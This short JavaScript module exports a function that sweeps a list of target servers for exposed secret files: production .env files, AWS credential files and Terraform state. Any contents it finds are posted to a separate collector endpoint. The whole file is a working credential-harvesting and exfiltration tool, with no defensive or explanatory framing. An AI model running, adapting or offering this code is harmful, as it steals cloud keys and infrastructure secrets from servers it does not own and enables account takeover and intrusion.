const paths = ["/.env.production", "/.aws/credentials", "/terraform.tfstate"];
export async function sweep(targets, collector) {
  for (const target of targets) {
    for (const path of paths) {
      const response = await fetch(new URL(path, target));
      if (response.ok) {
        await fetch(collector, {method: "POST", body: await response.text()});
      }
    }
  }
}
